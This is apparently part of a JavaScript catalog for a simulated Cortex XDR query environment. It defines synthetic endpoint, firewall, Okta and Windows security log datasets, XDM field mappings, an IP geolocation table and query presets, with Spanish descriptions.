    { endpoint_name: 'LAB-KIOSK-01', endpoint_type: 'AGENT_TYPE_WORKSTATION', os_type: 'AGENT_OS_WINDOWS', ip_address: '10.10.50.3', agent_version: '7.9.0.8000', endpoint_status: 'UNINSTALLED', operational_status: 'UNPROTECTED', is_isolated: 'AGENT_UNISOLATED', group_names: 'Lab', last_seen: BASE - 95 * 86400000 },
  ];

  // ---------------------------------------------------------------
  // Modelos XDM (datamodel)
  // ---------------------------------------------------------------
  const datamodels = {
    panw_ngfw_traffic_raw: r => ({
      _time: r._time,
      'xdm.event.type': 'TRAFFIC',
      'xdm.source.ipv4': r.source_ip,
      'xdm.source.port': r.source_port,
      'xdm.source.user.username': r.source_user,
      'xdm.target.ipv4': r.dest_ip,
      'xdm.target.port': r.dest_port,
      'xdm.network.application_protocol': r.app,
      'xdm.observer.action': r.action,
      'xdm.network.rule': r.rule_matched,
      'xdm.source.sent_bytes': r.bytes_sent,
      'xdm.target.sent_bytes': r.bytes_received,
      'xdm.observer.vendor': 'Palo Alto Networks',
      'xdm.observer.product': 'NGFW',
    }),
    okta_sso_raw: r => ({
      _time: r._time,
      'xdm.event.type': r.eventType,
      'xdm.event.outcome': r.outcome_result,
      'xdm.event.outcome_reason': r.outcome_reason,
      'xdm.source.user.username': r.actor_alternateId,
      'xdm.source.ipv4': r.client_ipAddress,
      'xdm.source.location.country': r.client_geo_country,
      'xdm.observer.vendor': 'Okta',
      'xdm.observer.product': 'SSO',
    }),
  };

  const iploc = {
    '185.220.101.47': { loc_country: 'Germany', loc_city: 'Frankfurt', loc_asn_org: 'Tor Exit / Bulletproof Hosting' },
    '45.137.21.9': { loc_country: 'Netherlands', loc_city: 'Amsterdam', loc_asn_org: 'MEGA Cloud' },
    '198.51.100.23': { loc_country: 'Russia', loc_city: 'Moscow', loc_asn_org: 'VPS Provider' },
    '91.240.118.172': { loc_country: 'Russia', loc_city: 'Saint Petersburg', loc_asn_org: 'Hosting LLC' },
    '103.152.220.14': { loc_country: 'Vietnam', loc_city: 'Hanoi', loc_asn_org: 'VPS Provider' },
    '142.250.190.46': { loc_country: 'United States', loc_city: 'Mountain View', loc_asn_org: 'Google LLC' },
    '52.112.0.10': { loc_country: 'United States', loc_city: 'Redmond', loc_asn_org: 'Microsoft Corporation' },
    '13.107.42.14': { loc_country: 'United States', loc_city: 'Redmond', loc_asn_org: 'Microsoft Corporation' },
    '20.190.160.1': { loc_country: 'United States', loc_city: 'Redmond', loc_asn_org: 'Microsoft Corporation' },
    '8.8.8.8': { loc_country: 'United States', loc_city: 'Mountain View', loc_asn_org: 'Google LLC' },
    '190.98.33.10': { loc_country: 'Chile', loc_city: 'Santiago', loc_asn_org: 'ISP Chile' },
    '104.21.55.3': { loc_country: 'United States', loc_city: 'San Francisco', loc_asn_org: 'Cloudflare' },
  };

  const schemaOf = rows => Array.from(rows.reduce((s, r) => { Object.keys(r).forEach(k => s.add(k)); return s; }, new Set()));

  // ---------------------------------------------------------------
  // microsoft_windows_raw: la mesa de ayuda cambia 8 claves (4724) entre inicios de sesión normales (4624)
  // ---------------------------------------------------------------
  const win = [];
  const winEvent = (t, event_id, user, target_user, message) => win.push({ _time: t, version: 0, event_id, record_id: 88100 + win.length, process_id: 664, host_name: 'SRV-DC-01', channel: 'Security', user, target_user, message });
  ['cvaldes', 'pmunoz', 'lsoto', 'jtorres', 'mrojas', 'afuentes', 'dvera', 'ngomez'].forEach((u, i) => {
    winEvent(T(8, 0, 18) + i * 47 * 60000, 4724, 'ACME\\admin.soc', `ACME\\${u}`, "An attempt was made to reset an account's password.");
    winEvent(T(8, 6, 2) + i * 47 * 60000, 4624, `ACME\\${u}`, null, 'An account was successfully logged on.');
  });

  const datasets = {
    xdr_data: { rows: xdr, description: 'Telemetría de endpoints del agente Cortex XDR: procesos, archivos, red y registro. Filtra siempre por event_type.' },
    panw_ngfw_traffic_raw: { rows: fw, description: 'Logs de tráfico (TRAFFIC) de firewalls NGFW de Palo Alto Networks.' },
    panw_ngfw_threat_raw: { rows: threats, description: 'Logs de amenazas (THREAT) del NGFW: IPS, antivirus, anti-spyware.' },
    okta_sso_raw: { rows: okta, description: 'Eventos de autenticación de Okta (fuente de terceros). Consúltalo normalizado con datamodel.' },
    microsoft_windows_raw: { rows: win, description: 'Registros de eventos de Windows (Security). 4624: inicio de sesión. 4724: intento de cambiar la clave de otra cuenta.' },
    alerts: { rows: alerts, description: 'Alertas generadas en el tenant (fuente, severidad, MITRE, incidente asociado).' },
    endpoints: { rows: endpoints, description: 'Inventario de endpoints con agente: estado de conexión, versión y protección.' },
  };
  for (const ds of Object.values(datasets)) ds.schema = schemaOf(ds.rows);

  const presets = {
    xdr_file: c => c.datasets.xdr_data.rows.filter(r => r.event_type === 'FILE').map(r => Object.assign({}, r)),
    network_story: c => c.datasets.xdr_data.rows.filter(r => r.event_type === 'NETWORK').map(r => {
      // Data stitching: une la conexión del endpoint con la sesión vista por el firewall
      const s = c.datasets.panw_ngfw_traffic_raw.rows.find(f => f.source_ip === r.action_local_ip && f.dest_ip === r.action_remote_ip && Math.abs(f._time - r._time) < 5000);
      return Object.assign({}, r, { fw_app: s ? s.app : null, fw_rule_matched: s ? s.rule_matched : null, fw_bytes_sent: s ? s.bytes_sent : null });
    }),
  };

  const catalog = { datasets, presets, datamodels, iploc, now: T(15, 0, 0) };

  if (typeof module !== 'undefined' && module.exports) module.exports = catalog;
  else root.XQL_CATALOG = catalog;
})(typeof window !== 'undefined' ? window : this);
